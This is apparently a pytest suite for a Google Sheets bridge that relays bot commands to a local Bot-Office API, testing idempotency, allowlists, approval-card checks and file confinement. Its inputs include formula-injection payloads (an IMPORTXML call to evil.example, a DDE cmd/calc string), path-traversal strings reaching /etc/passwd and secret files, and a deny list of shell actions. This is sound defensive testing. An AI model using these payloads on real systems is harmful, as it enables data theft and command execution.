"""Unit tests for botoffice.sheets_bridge (Google Sheets Control Plane Bridge)."""
from __future__ import annotations

import json
import os
import urllib.parse
from pathlib import Path
from typing import Any

import pytest

from botoffice import sheets_bridge as sb


# --- Fakes / helpers ---


OWNER = "owner@example.com"
SA_EMAIL = "bridge@project.iam.gserviceaccount.com"
QUEUE_SHEET_ID = list(sb.SCHEMA_HEADERS).index(sb.TAB_COMMAND_QUEUE)


def protected_queue(**change: Any) -> dict[str, Any]:
    entry = {"protectedRangeId": 1, "range": {"sheetId": QUEUE_SHEET_ID, "startColumnIndex": 0,
                                              "endColumnIndex": 6},
             "warningOnly": False, "editors": {"users": [OWNER, SA_EMAIL]}}
    entry.update(change)
    return entry


class FakeSheetsTransport:
    """In-memory Google Sheets v4 HTTP transport capturing every request for assertions."""

    def __init__(self, initial_tabs: dict[str, list[list[str]]] | None = None) -> None:
        self.tabs: dict[str, list[list[str]]] = initial_tabs or {
            tab: [list(header)] for tab, header in sb.SCHEMA_HEADERS.items()
        }
        self.calls: list[dict[str, Any]] = []
        self.inject_errors: list[tuple[int, dict[str, str]]] = []
        # 0.12.62: Command_Queue protected to the owner and the bridge's service account
        self.protection: list[dict[str, Any]] = [protected_queue()]

    def __call__(
        self,
        method: str,
        url: str,
        headers: dict[str, str],
        body: bytes | None = None,
    ) -> tuple[int, dict[str, str], bytes]:
        payload = json.loads(body.decode("utf-8")) if body else None
        self.calls.append({"method": method, "url": url, "headers": dict(headers), "payload": payload})

        if self.inject_errors:
            code, err_headers = self.inject_errors.pop(0)
            return code, err_headers, json.dumps({"error": {"code": code}}).encode("utf-8")

        parsed = urllib.parse.urlparse(url)
        path = urllib.parse.unquote(parsed.path)

        # Metadata GET
        if method == "GET" and "/values/" not in path:
            sheets = [{"properties": {"title": name, "sheetId": index}} for index, name in enumerate(self.tabs)]
            for sheet in sheets:
                if sheet["properties"]["title"] == sb.TAB_COMMAND_QUEUE:
                    sheet["protectedRanges"] = self.protection
            return 200, {}, json.dumps({"sheets": sheets}).encode("utf-8")

        # batchUpdate (addSheet)
        if method == "POST" and path.endswith(":batchUpdate"):
            for req in (payload or {}).get("requests", []):
                title = req.get("addSheet", {}).get("properties", {}).get("title")
                if title and title not in self.tabs:
                    self.tabs[title] = []
            return 200, {}, b"{}"

        # values/* endpoints
        after_values = path.split("/values/", 1)[1]
        if after_values.endswith(":clear"):
            tab = after_values[:-6].split("!", 1)[0]
            self.tabs[tab] = []
            return 200, {}, b"{}"

        if after_values.endswith(":append"):
            range_part = after_values[:-7]
            tab = range_part.split("!", 1)[0]
            rows = (payload or {}).get("values", [])
            self.tabs.setdefault(tab, []).extend(rows)
            return 200, {}, b"{}"

        tab, _, cell_range = after_values.partition("!")
        if method == "GET":
            rows = self.tabs.get(tab, [])
            if cell_range == "1:1":
                return 200, {}, json.dumps({"values": rows[:1]}).encode("utf-8")
            if cell_range.startswith("A2"):
                return 200, {}, json.dumps({"values": rows[1:]}).encode("utf-8")
            return 200, {}, json.dumps({"values": rows}).encode("utf-8")

        if method == "PUT":
            values = (payload or {}).get("values", [])
            if cell_range == "A1":
                self.tabs[tab] = [list(r) for r in values]
            elif cell_range.startswith("G") and ":H" in cell_range:
                row_num = int(cell_range.split(":", 1)[0][1:])
                idx = row_num - 1
                while len(self.tabs.setdefault(tab, [])) <= idx:
                    self.tabs[tab].append([""] * 8)
                target = (self.tabs[tab][idx] + [""] * 8)[:8]
                target[6] = values[0][0]
                target[7] = values[0][1]
                self.tabs[tab][idx] = target
            return 200, {}, b"{}"

        return 404, {}, b"{}"


class FakeBotOfficeTransport:
    """In-memory loopback Bot-Office /v1/* HTTP transport."""

    def __init__(self) -> None:
        self.bots: list[dict[str, Any]] = [
            {
                "id": "11111111-1111-1111-1111-111111111111",
                "name": "Web Lead (BO)",
                "status": "idle",
                "unread_count": 2,
                "updated_at": "2026-11-29T21:00:00Z",
            },
            {
                "id": "22222222-2222-2222-2222-222222222222",
                "name": "DPE (BO)",
                "status": "working",
                "unread_count": 0,
                "updated_at": "2026-11-29T21:05:00Z",
            },
        ]
        self.tasks: list[dict[str, Any]] = [
            {
                "id": "aaaa1111-1111-1111-1111-111111111111",
                "bot_id": "22222222-2222-2222-2222-222222222222",
                "title": "Verify pipeline ingestion",
                "stage": "in_progress",
            }
        ]
        self.jobs: list[dict[str, Any]] = [
            {
                "id": "bbbb1111-1111-1111-1111-111111111111",
                "bot_id": "11111111-1111-1111-1111-111111111111",
                "status": "succeeded",
                "outcome": "done",
                "finished_at": "2026-11-29T20:55:00Z",
            }
        ]
        self.needs_you: list[dict[str, Any]] = [
            {
                "id": "q:q-123:open",
                "kind": "question",
                "state": "open",
                "bot_id": "11111111-1111-1111-1111-111111111111",
                "bot_name": "Web Lead (BO)",
                "question_id": "q-123",
                "title": "Question",
                "ask": "Web Lead (BO) asks: Deploy to staging?",
                "at": "2026-11-29T21:10:00Z",
                "actions": ["answer", "skip"],
            },
            {
                "id": "p:42:pending",
                "kind": "approval",
                "state": "pending",
                "bot_id": "11111111-1111-1111-1111-111111111111",
                "bot_name": "Web Lead (BO)",
                "approval_id": 42,
                "title": "Approval #42",
                "ask": "Approval card should not duplicate in Inbox_Questions",
                "at": "2026-11-29T21:11:00Z",
            },
        ]
        self.approvals: list[dict[str, Any]] = [
            {
                "id": 42,
                "bot_id": "11111111-1111-1111-1111-111111111111",
                "preset": "outbound",
                "status": "pending",
                "created_at": "2026-11-29T21:11:00Z",
                "expires_at": "2099-11-30T21:11:00Z",
                "summary": "git push origin main",
            }
        ]
        self.calls: list[dict[str, Any]] = []
        self.server_refusal = ""
        # path -> (status, raw body) served instead of the normal answer (a failing or truncated read)
        self.overrides: dict[str, tuple[int, bytes]] = {}

    def __call__(
        self,
        method: str,
        url: str,
        headers: dict[str, str],
        body: bytes | None = None,
    ) -> tuple[int, dict[str, str], bytes]:
        payload = json.loads(body.decode("utf-8")) if body else None
        path = urllib.parse.urlparse(url).path
        self.calls.append({"method": method, "path": path, "headers": dict(headers), "payload": payload})

        if method == "GET" and path in self.overrides:
            code, raw = self.overrides[path]
            return code, {}, raw
        if method == "GET" and path == "/v1/bots":
            return 200, {}, json.dumps(self.bots).encode("utf-8")
        if method == "GET" and path == "/v1/tasks":
            return 200, {}, json.dumps(self.tasks).encode("utf-8")
        if method == "GET" and path == "/v1/jobs":
            return 200, {}, json.dumps(self.jobs).encode("utf-8")
        if method == "GET" and path == "/v1/jobs/latest":
            return 200, {}, json.dumps(self.jobs).encode("utf-8")
        if method == "GET" and path == "/v1/needs-you":
            return 200, {}, json.dumps(self.needs_you).encode("utf-8")
        if method == "GET" and path == "/v1/approvals":
            return 200, {}, json.dumps(self.approvals).encode("utf-8")
        if method == "POST" and path == "/v1/approvals/42/approve-remote" and self.server_refusal:
            return 409, {}, json.dumps({"detail": self.server_refusal}).encode()
        if method == "POST" and path in ("/v1/approvals/42/approve-remote", "/v1/approvals/42/deny"):
            return 200, {}, json.dumps({"status": "decided"}).encode()
        if method == "POST" and path.endswith("/tasks"):
            return 201, {}, json.dumps({"id": "new-task-1", **(payload or {})}).encode("utf-8")
        if method == "POST" and path.endswith("/messages"):
            return 201, {}, json.dumps({"delivery": "start", "message": {"id": 99}}).encode("utf-8")
        if method == "POST" and "/questions/" in path and path.endswith("/answer"):
            return 200, {}, json.dumps({"status": "answered", "question_id": "q-123"}).encode("utf-8")
        return 404, {}, json.dumps({"detail": "not found"}).encode("utf-8")


@pytest.fixture
def harness(tmp_path: Path):
    reports_dir = tmp_path / "bot-office-reports"
    reports_dir.mkdir(parents=True)
    private_dir = tmp_path / "bot-office-private"
    private_dir.mkdir(parents=True)
    grok_mirror_dir = tmp_path / "grok-mirror"
    grok_mirror_dir.mkdir(parents=True)

    sa_key = private_dir / "google-sheets-sa.json"
    sa_key.write_text("{}", encoding="utf-8")
    os.chmod(sa_key, 0o600)

    config = sb.BridgeConfig(
        spreadsheet_id="1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789",
        sa_key_path=sa_key,
        bo_api_url="http://127.0.0.1:8787",
        bo_token="test-bo-token",
        bo_token_file=None,
        state_db_path=tmp_path / "state" / "seen.db",
        reports_dir=reports_dir,
        approvals_audit_path=tmp_path / "approvals.jsonl",
        github_token="ghp_test_token_12345",
        private_dir=private_dir,
        grok_mirror_dir=grok_mirror_dir,
        owner_emails=(OWNER,),
        service_account_email=SA_EMAIL,
    )
    sheets_transport = FakeSheetsTransport()
    bo_transport = FakeBotOfficeTransport()
    github_calls: list[dict[str, Any]] = []

    def fake_github_transport(
        method: str, url: str, headers: dict[str, str], body: bytes | None = None
    ) -> tuple[int, dict[str, str], bytes]:
        payload = json.loads(body.decode("utf-8")) if body else None
        github_calls.append({"method": method, "url": url, "headers": dict(headers), "payload": payload})
        return 201, {}, json.dumps({"number": 77, "html_url": "https://github.com/Joshua-Scarle/Bot-Office/issues/77"}).encode("utf-8")

    sleeps: list[float] = []
    sheets_client = sb.SheetsApiClient(
        config.spreadsheet_id,
        lambda: "fake-google-token",
        transport=sheets_transport,
        sleep_fn=sleeps.append,
    )
    bo_client = sb.BotOfficeClient(
        config.bo_api_url,
        config.resolve_bo_token,
        transport=bo_transport,
    )
    ledger = sb.IdempotencyLedger(config.state_db_path)
    bridge = sb.SheetsBridge(
        config,
        sheets_client,
        bo_client,
        ledger,
        github_transport=fake_github_transport,
        sleep_fn=sleeps.append,
    )
    return {
        "bridge": bridge,
        "config": config,
        "sheets": sheets_transport,
        "bo": bo_transport,
        "ledger": ledger,
        "github_calls": github_calls,
        "sleeps": sleeps,
        "reports_dir": reports_dir,
        "private_dir": private_dir,
        "grok_mirror_dir": grok_mirror_dir,
    }


# --- 1. Idempotency ---


def test_idempotency_never_executes_same_cmd_id_twice(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    bo: FakeBotOfficeTransport = harness["bo"]

    # Two rows with the exact same cmd_id
    sheets.tabs[sb.TAB_COMMAND_QUEUE].append(
        ["cmd-dup-1", "2026-11-29T22:00:00Z", "gemini", "send_message", "Web Lead (BO)", '{"text":"hello"}', "PENDING", ""]
    )
    sheets.tabs[sb.TAB_COMMAND_QUEUE].append(
        ["cmd-dup-1", "2026-11-29T22:00:05Z", "gemini", "send_message", "Web Lead (BO)", '{"text":"hello"}', "PENDING", ""]
    )

    outcomes = bridge.poll_commands()
    assert len(outcomes) == 2
    assert outcomes[0].status == "DONE"
    assert outcomes[1].status == "DUPLICATE"

    # Bot Office POST /messages must have been called ONCE only
    msg_posts = [c for c in bo.calls if c["method"] == "POST" and c["path"].endswith("/messages")]
    assert len(msg_posts) == 1

    # Re-marking row 2 PENDING manually and polling again must still not re-execute
    sheets.tabs[sb.TAB_COMMAND_QUEUE][1][6] = "PENDING"
    outcomes2 = bridge.poll_commands()
    assert len(outcomes2) == 1
    assert outcomes2[0].status == "DUPLICATE"
    msg_posts_after = [c for c in bo.calls if c["method"] == "POST" and c["path"].endswith("/messages")]
    assert len(msg_posts_after) == 1


# --- 2. RAW value escaping & formula injection defense ---


def test_all_sheets_writes_use_raw_and_escape_formulas(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    bo: FakeBotOfficeTransport = harness["bo"]

    # Inject formula payloads into bot name / approval summary
    bo.bots[0]["name"] = '=IMPORTXML("https://evil.example/x", "//a")'
    bo.approvals[0]["summary"] = "+cmd|' /C calc'!A0"
    bo.needs_you[0]["ask"] = "@SUM(1+1)*cmd|' /C calc'!A0"

    bridge.sync_state(force=True)

    # Every PUT or POST to /values/ (except :clear) MUST use valueInputOption=RAW
    value_writes = [
        c for c in sheets.calls
        if "/values/" in c["url"] and c["method"] in ("PUT", "POST") and not c["url"].endswith(":clear")
    ]
    assert value_writes, "expected at least one values write"
    for call in value_writes:
        assert "valueInputOption=RAW" in call["url"]
        assert "USER_ENTERED" not in call["url"]

    # Verify leading formula triggers are neutralized with leading apostrophe
    bot_names = [row[1] for row in sheets.tabs[sb.TAB_BOTS][1:]]
    assert any(name.startswith("'=IMPORTXML") for name in bot_names)
    approval_summaries = [row[6] for row in sheets.tabs[sb.TAB_APPROVALS][1:]]
    assert any(s.startswith("'+cmd|") for s in approval_summaries)
    inbox_summaries = [row[4] for row in sheets.tabs[sb.TAB_INBOX_QUESTIONS][1:]]
    assert any(s.startswith("'@SUM") for s in inbox_summaries)

    # Plain numbers and JSON strings are not altered
    assert sb.sanitize_cell(200) == "200"
    assert sb.sanitize_cell(0) == "0"
    assert sb.sanitize_cell('{"ok":true}') == '{"ok":true}'
    assert sb.sanitize_cell("-1+1") == "'-1+1"
    assert sb.sanitize_cell("\t=1+1") == "'\t=1+1"


# --- 3. Allowlist enforcement (all 6 allowed actions) ---


def test_allowed_actions_dispatch_correctly(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    bo: FakeBotOfficeTransport = harness["bo"]
    reports_dir: Path = harness["reports_dir"]
    github_calls: list[dict[str, Any]] = harness["github_calls"]

    report_file = reports_dir / "dpe" / "2026-11-29.md"
    report_file.parent.mkdir(parents=True)
    report_file.write_text("# Daily Report\nAll checks green.\n", encoding="utf-8")

    sheets.tabs[sb.TAB_COMMAND_QUEUE].extend(
        [
            [
                "cmd-1", "2026-11-29T22:00:00Z", "gemini", "assign_task", "Web Lead (BO)",
                json.dumps({"title": "Fix header", "goal": "Update nav", "priority": "high", "start": True}),
                "PENDING", "",
            ],
            [
                "cmd-2", "2026-11-29T22:01:00Z", "gemini", "send_message", "DPE (BO)",
                json.dumps({"text": "Please summarize batch 4", "mode": "steer"}),
                "PENDING", "",
            ],
            [
                "cmd-3", "2026-11-29T22:02:00Z", "gemini", "reply_question", "Web Lead (BO)",
                json.dumps({"question_id": "q-123", "custom": "Wait until Monday"}),
                "PENDING", "",
            ],
            [
                "cmd-4", "2026-11-29T22:03:00Z", "gemini", "read_report", "",
                json.dumps({"path": "dpe/2026-11-29.md"}),
                "PENDING", "",
            ],
            [
                "cmd-5", "2026-11-29T22:04:00Z", "gemini", "create_github_issue", "",
                json.dumps({"title": "Bridge health check", "body": "Details here", "labels": ["ops"]}),
                "PENDING", "",
            ],
            [
                "cmd-6", "2026-11-29T22:05:00Z", "gemini", "refresh_state", "",
                "{}",
                "PENDING", "",
            ],
        ]
    )

    outcomes = bridge.poll_commands()
    assert [o.status for o in outcomes] == ["DONE"] * 6
    assert all(o.ok for o in outcomes)

    # Verify Bot-Office API endpoints hit
    bo_post_paths = [c["path"] for c in bo.calls if c["method"] == "POST"]
    assert "/v1/bots/11111111-1111-1111-1111-111111111111/tasks" in bo_post_paths
    assert "/v1/bots/22222222-2222-2222-2222-222222222222/messages" in bo_post_paths
    assert "/v1/bots/11111111-1111-1111-1111-111111111111/questions/q-123/answer" in bo_post_paths

    # Verify read_report content
    assert "All checks green." in outcomes[3].response_obj["content"]

    # Verify GitHub issue targeted strictly Joshua-Scarle/Bot-Office
    assert len(github_calls) == 1
    assert github_calls[0]["url"] == "https://api.github.com/repos/Joshua-Scarle/Bot-Office/issues"

    # Verify Command_Queue ownership: only G:H updated, A:F untouched
    queue_writes = [
        c for c in sheets.calls
        if c["method"] == "PUT" and f"{sb.TAB_COMMAND_QUEUE}!" in urllib.parse.unquote(c["url"])
    ]
    assert len(queue_writes) == 6
    for qw in queue_writes:
        decoded_url = urllib.parse.unquote(qw["url"])
        assert "!G" in decoded_url and ":H" in decoded_url

    # Verify 6 rows appended to Command_Results
    assert len(sheets.tabs[sb.TAB_COMMAND_RESULTS]) == 1 + 6


# --- 4. Hard-denial of approve_card, shell, merges, deploys, spend, repo delete, path traversal ---


@pytest.mark.parametrize(
    "action",
    [
        "approve",
        "approve_approval",
        "merge",
        "merge_pr",
        "deploy",
        "spend",
        "delete_repo",
        "shell",
        "exec_shell",
        "bash",
        "sudo",
        "exec_desktop",
        "unknown_custom_action",
    ],
)
def test_hard_denied_actions_are_rejected_and_audited(harness, action: str):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    bo: FakeBotOfficeTransport = harness["bo"]
    ledger: sb.IdempotencyLedger = harness["ledger"]

    sheets.tabs[sb.TAB_COMMAND_QUEUE].append(
        [f"cmd-deny-{action}", "2026-11-29T22:10:00Z", "gemini", action, "Web Lead (BO)", '{"card_id":42}', "PENDING", ""]
    )
    outcomes = bridge.poll_commands()
    assert len(outcomes) == 1
    assert outcomes[0].status == "REJECTED"
    assert outcomes[0].ok is False
    assert outcomes[0].code == 403

    # Zero mutating calls to Bot-Office
    assert [c for c in bo.calls if c["method"] != "GET"] == []

    # Audit log must record the rejection
    audits = ledger.list_audit()
    assert any(a["cmd_id"] == f"cmd-deny-{action}" and a["decision"] == "REJECTED" for a in audits)


def test_create_github_issue_rejects_other_repos(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    github_calls: list[dict[str, Any]] = harness["github_calls"]

    sheets.tabs[sb.TAB_COMMAND_QUEUE].append(
        [
            "cmd-gh-bad-repo", "2026-11-29T22:11:00Z", "gemini", "create_github_issue", "",
            json.dumps({"repo": "Joshua-Scarle/PrintPilot", "title": "Nope"}),
            "PENDING", "",
        ]
    )
    outcomes = bridge.poll_commands()
    assert outcomes[0].status == "REJECTED"
    assert outcomes[0].code == 403
    assert github_calls == []


def test_read_report_blocks_path_traversal_symlinks_and_forbidden_dirs(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    reports_dir: Path = harness["reports_dir"]
    private_dir: Path = harness["private_dir"]
    grok_mirror_dir: Path = harness["grok_mirror_dir"]

    secret_file = private_dir / "secret.txt"
    secret_file.write_text("TOP_SECRET", encoding="utf-8")
    mirror_file = grok_mirror_dir / "notes.md"
    mirror_file.write_text("MIRROR_DATA", encoding="utf-8")

    # Symlink inside reports_dir pointing to private_dir/secret.txt
    evil_link = reports_dir / "escape.md"
    evil_link.symlink_to(secret_file)

    bad_paths = [
        "../bot-office-private/secret.txt",
        "dpe/../../bot-office-private/secret.txt",
        str(secret_file),
        str(mirror_file),
        "/workspace/secure/keys.env",
        "escape.md",
        "/etc/passwd",
        "bad\x00path.md",
    ]
    for idx, bad_path in enumerate(bad_paths):
        sheets.tabs[sb.TAB_COMMAND_QUEUE].append(
            [f"cmd-trav-{idx}", "2026-11-29T22:12:00Z", "gemini", "read_report", "", json.dumps({"path": bad_path}), "PENDING", ""]
        )

    outcomes = bridge.poll_commands()
    assert len(outcomes) == len(bad_paths)
    for out in outcomes:
        assert out.status == "REJECTED"
        assert out.code == 403
        assert "TOP_SECRET" not in json.dumps(out.response_obj)
        assert "MIRROR_DATA" not in json.dumps(out.response_obj)


# --- 5. Truncation at 45,000 chars ---


def test_truncation_at_45000_chars(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    bo: FakeBotOfficeTransport = harness["bo"]
    reports_dir: Path = harness["reports_dir"]

    # Oversized Inbox_Questions item
    bo.needs_you[0]["ask"] = "Q" * 60_000
    bridge.sync_state(force=True)
    inbox_full_text = sheets.tabs[sb.TAB_INBOX_QUESTIONS][1][5]
    assert len(inbox_full_text) <= sb.MAX_CELL_CHARS
    assert inbox_full_text.endswith(sb.TRUNCATION_SUFFIX)

    # Oversized report -> Command_Results response_json truncated <= 45,000 chars
    huge_report = reports_dir / "huge.md"
    huge_report.write_text("X" * 70_000, encoding="utf-8")
    sheets.tabs[sb.TAB_COMMAND_QUEUE].append(
        ["cmd-huge", "2026-11-29T22:15:00Z", "gemini", "read_report", "", json.dumps({"path": "huge.md"}), "PENDING", ""]
    )
    outcomes = bridge.poll_commands()
    assert outcomes[0].status == "DONE"
    result_row = sheets.tabs[sb.TAB_COMMAND_RESULTS][-1]
    assert len(result_row[5]) <= sb.MAX_CELL_CHARS


# --- 6. Hash-gated state mirroring ---


def test_hash_gated_state_mirroring(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    bo: FakeBotOfficeTransport = harness["bo"]

    first = bridge.sync_state(force=False)
    assert first == {sb.TAB_BOTS: True, sb.TAB_INBOX_QUESTIONS: True, sb.TAB_APPROVALS: True}

    # Unchanged state -> zero rewrites to Bots, Inbox_Questions, Approvals
    second = bridge.sync_state(force=False)
    assert second == {sb.TAB_BOTS: False, sb.TAB_INBOX_QUESTIONS: False, sb.TAB_APPROVALS: False}

    # Mutate only one bot's unread_count -> only Bots tab rewrites
    bo.bots[0]["unread_count"] = 5
    third = bridge.sync_state(force=False)
    assert third == {sb.TAB_BOTS: True, sb.TAB_INBOX_QUESTIONS: False, sb.TAB_APPROVALS: False}

    # Force=True rewrites all three tabs even when unchanged
    fourth = bridge.sync_state(force=True)
    assert fourth == {sb.TAB_BOTS: True, sb.TAB_INBOX_QUESTIONS: True, sb.TAB_APPROVALS: True}


# --- 7. Loopback URL validation, 0600 private file check, and 429/5xx backoff ---


def test_loopback_validation_and_private_file_permissions(tmp_path: Path):
    assert sb.validate_loopback_url("http://127.0.0.1:8787/") == "http://127.0.0.1:8787"
    assert sb.validate_loopback_url("http://localhost:8787") == "http://localhost:8787"
    with pytest.raises(sb.ConfigError):
        sb.validate_loopback_url("https://217-77-12-79.sslip.io")
    with pytest.raises(sb.ConfigError):
        sb.validate_loopback_url("http://192.168.1.50:8787")

    loose_file = tmp_path / "loose.json"
    loose_file.write_text("{}", encoding="utf-8")
    os.chmod(loose_file, 0o644)
    with pytest.raises(sb.ConfigError, match="chmod 600"):
        sb.check_private_file(loose_file)

    strict_file = tmp_path / "strict.json"
    strict_file.write_text("{}", encoding="utf-8")
    os.chmod(strict_file, 0o600)
    sb.check_private_file(strict_file)

    link_file = tmp_path / "link.json"
    link_file.symlink_to(strict_file)
    with pytest.raises(sb.ConfigError, match="symlink"):
        sb.check_private_file(link_file)


def test_backoff_on_429_and_5xx_capped_at_60s(harness):
    sheets: FakeSheetsTransport = harness["sheets"]
    sleeps: list[float] = harness["sleeps"]
    client = harness["bridge"].sheets

    # Inject a 429 and a 503 before succeeding
    sheets.inject_errors = [(429, {"retry-after": "5"}), (503, {})]
    rows = client.get_values(f"{sb.TAB_COMMAND_QUEUE}!A2:H")
    assert rows == []
    assert len(sleeps) == 2
    assert 0 < sleeps[0] <= sb.MAX_BACKOFF_S
    assert 0 < sleeps[1] <= sb.MAX_BACKOFF_S

    # Verify hard cap at 60s even for huge attempt count or Retry-After
    assert sb.compute_backoff_delay(20, rng=lambda a, b: b) == 60.0
    assert sb.compute_backoff_delay(1, retry_after_s=999.0) == 60.0


def queue_card(harness, action="approve_card", card_id=42, cmd_id="card-command"):
    harness["sheets"].tabs[sb.TAB_COMMAND_QUEUE].append(
        [cmd_id, "", "joshua", action, "", json.dumps({"card_id": card_id}), "PENDING", ""]
    )
    return harness["bridge"].poll_commands()[-1]


@pytest.mark.parametrize("action,verb", [("approve_card", "approve-remote"), ("deny_card", "deny")])
def test_card_decision_and_audit(harness, action, verb):
    outcome = queue_card(harness, action)
    assert outcome.ok
    assert any(c["path"] == f"/v1/approvals/42/{verb}" for c in harness["bo"].calls)
    audit = json.loads(harness["config"].approvals_audit_path.read_text())
    assert (audit["actor_unverified"], audit["card_id"], audit["summary"], audit["result"]["status"]) == (
        "joshua", 42, "git push origin main", "DONE")
    assert audit["queue_editors"] == sorted([OWNER, SA_EMAIL])
    assert harness["sheets"].tabs[sb.TAB_COMMAND_RESULTS][-1][0] == "card-command"
    rows = harness["bridge"].build_approvals_rows()
    assert rows[0][0] == "42" and rows[0][1] and rows[0][4] and rows[0][5] and rows[0][6]


@pytest.mark.parametrize("change,card_id,reason", [
    ({}, "abc", "numeric"), ({}, 123, "unknown"),
    ({"status": "approved"}, 42, "not pending"),
    ({"status": "expired"}, 42, "not pending"),
    ({"expires_at": "2000-01-01T00:00:00Z"}, 42, "expired"),
])
@pytest.mark.parametrize("action", ["approve_card", "deny_card"])
def test_card_must_be_pending(harness, change, card_id, reason, action):
    harness["bo"].approvals[0].update(change)
    result = queue_card(harness, action, card_id)
    assert result.status == "REJECTED" and reason in result.summary
    assert not [c for c in harness["bo"].calls if c["method"] == "POST"]
    assert len(harness["sheets"].tabs[sb.TAB_COMMAND_RESULTS]) == 2
    assert len(harness["config"].approvals_audit_path.read_text().splitlines()) == 1


def test_approve_uses_only_the_server_checked_route(harness):
    """Review #1: the bridge never screens text or calls the generic /approve route; the server decides."""
    harness["bo"].approvals[0]["summary"] = "gh api repos/o/r -X DELETE"
    harness["bo"].server_refusal = "not approvable from sheets: a protected action (deleting a repository)"
    result = queue_card(harness)
    posts = [c for c in harness["bo"].calls if c["method"] == "POST"]
    assert [c["path"] for c in posts] == ["/v1/approvals/42/approve-remote"]
    assert posts[0]["payload"] == {"channel": "sheets"}
    assert result.status == "REJECTED" and result.code == 409 and "protected action" in result.summary


def test_card_without_summary_goes_to_the_server(harness):
    harness["bo"].approvals[0]["summary"] = ""
    assert queue_card(harness).ok   # bot-written text is data only: the server's classes decide


@pytest.mark.parametrize("protection,reason", [
    ([], "not protected"),
    ([protected_queue(editors={"users": [OWNER, SA_EMAIL, "gemini-helper@example.com"]})], "not in SHEETS_BRIDGE"),
    ([protected_queue(editors={"users": [OWNER], "domainUsersCanEdit": True})], "domain"),
    ([protected_queue(editors={"users": [OWNER], "groups": ["team@example.com"]})], "groups"),
    ([protected_queue(editors={})], "not visible"),
    ([protected_queue(warningOnly=True)], "warning-only"),
    ([protected_queue(range={"sheetId": QUEUE_SHEET_ID, "startColumnIndex": 0, "endColumnIndex": 3})], "A2:F"),
    ([protected_queue(range={"sheetId": QUEUE_SHEET_ID, "startRowIndex": 5})], "A2:F"),
    ([protected_queue(range={"sheetId": QUEUE_SHEET_ID, "endRowIndex": 50})], "A2:F"),
    ([protected_queue(range={"sheetId": QUEUE_SHEET_ID + 1})], "not protected"),
    ([protected_queue(unprotectedRanges=[{"sheetId": QUEUE_SHEET_ID, "startRowIndex": 9}])], "unprotected"),
])
@pytest.mark.parametrize("action", ["approve_card", "deny_card"])
def test_card_decisions_need_owner_only_queue(harness, protection, reason, action):
    """Review #2: only rows Google lets the configured owner emails (or the bridge) write can decide cards."""
    harness["sheets"].protection = protection
    result = queue_card(harness, action)
    assert result.status == "REJECTED" and reason in result.summary
    assert not [c for c in harness["bo"].calls if c["method"] == "POST"]


def test_whole_sheet_protection_is_accepted(harness):
    harness["sheets"].protection = [protected_queue(range={"sheetId": QUEUE_SHEET_ID})]
    assert queue_card(harness).ok


def test_card_decisions_need_configured_owner_emails(harness):
    from dataclasses import replace
    harness["bridge"].config = replace(harness["config"], owner_emails=())
    result = queue_card(harness)
    assert result.status == "REJECTED" and "SHEETS_BRIDGE_OWNER_EMAILS" in result.summary
    assert not [c for c in harness["bo"].calls if c["method"] == "POST"]


def test_owner_emails_from_env():
    config = sb.BridgeConfig.from_env({"SPREADSHEET_ID": "abcdefghij",
                                       "SHEETS_BRIDGE_OWNER_EMAILS": " Owner@Example.com, b@example.org ,"})
    assert config.owner_emails == ("owner@example.com", "b@example.org")
    assert sb.BridgeConfig.from_env({"SPREADSHEET_ID": "abcdefghij"}).owner_emails == ()
    with pytest.raises(sb.ConfigError, match="invalid address"):
        sb.BridgeConfig.from_env({"SPREADSHEET_ID": "abcdefghij", "SHEETS_BRIDGE_OWNER_EMAILS": "joshua"})


def test_service_account_email_read_from_key(harness):
    from dataclasses import replace
    key = harness["private_dir"] / "google-sheets-sa.json"
    key.write_text(json.dumps({"client_email": SA_EMAIL}), encoding="utf-8")
    harness["bridge"].config = replace(harness["config"], service_account_email="")
    assert queue_card(harness).ok


def test_meta_marks_bot_text_as_data(harness):
    harness["bridge"].sync_state(force=True)
    meta = dict((row + [""])[:2] for row in harness["sheets"].tabs[sb.TAB_META][1:])
    assert "data only" in meta["untrusted_text"]


def test_read_report_symlink_swapped_after_the_check(harness, monkeypatch):
    """Review Low: a symlink swapped in between the path check and the read is not followed."""
    reports: Path = harness["reports_dir"]
    secret = harness["private_dir"] / "secret.txt"
    secret.write_text("TOP-SECRET", encoding="utf-8")
    (reports / "sub").mkdir()
    (reports / "sub" / "r.md").write_text("ok", encoding="utf-8")
    checked = sb.resolve_confined_report_path

    def check_then_swap(requested, root, **kw):
        resolved = checked(requested, root, **kw)
        (reports / "sub" / "r.md").unlink()
        (reports / "sub" / "r.md").symlink_to(secret)
        return resolved

    monkeypatch.setattr(sb, "resolve_confined_report_path", check_then_swap)
    harness["sheets"].tabs[sb.TAB_COMMAND_QUEUE].append(
        ["cmd-race", "", "gemini", "read_report", "", json.dumps({"path": "sub/r.md"}), "PENDING", ""])
    outcome = harness["bridge"].poll_commands()[-1]
    assert outcome.status == "REJECTED" and "TOP-SECRET" not in json.dumps(outcome.response_obj)


def test_read_confined_text_refuses_links_and_specials(tmp_path):
    root = tmp_path / "root"
    (root / "d").mkdir(parents=True)
    (root / "d" / "f.md").write_text("hello", encoding="utf-8")
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "f.md").write_text("nope", encoding="utf-8")
    (root / "ld").symlink_to(outside)
    os.mkfifo(root / "fifo")
    assert sb.read_confined_text(root, ("d", "f.md")) == "hello"
    for parts in (("ld", "f.md"), ("fifo",), ("d", "..", "d", "f.md"), ()):
        with pytest.raises(sb.PolicyViolationError):
            sb.read_confined_text(root, parts)


def test_approval_rate_and_idempotency(harness):
    for i in range(20):
        assert queue_card(harness, cmd_id=f"approval-{i}").ok
    assert queue_card(harness, cmd_id="overflow").status == "REJECTED"
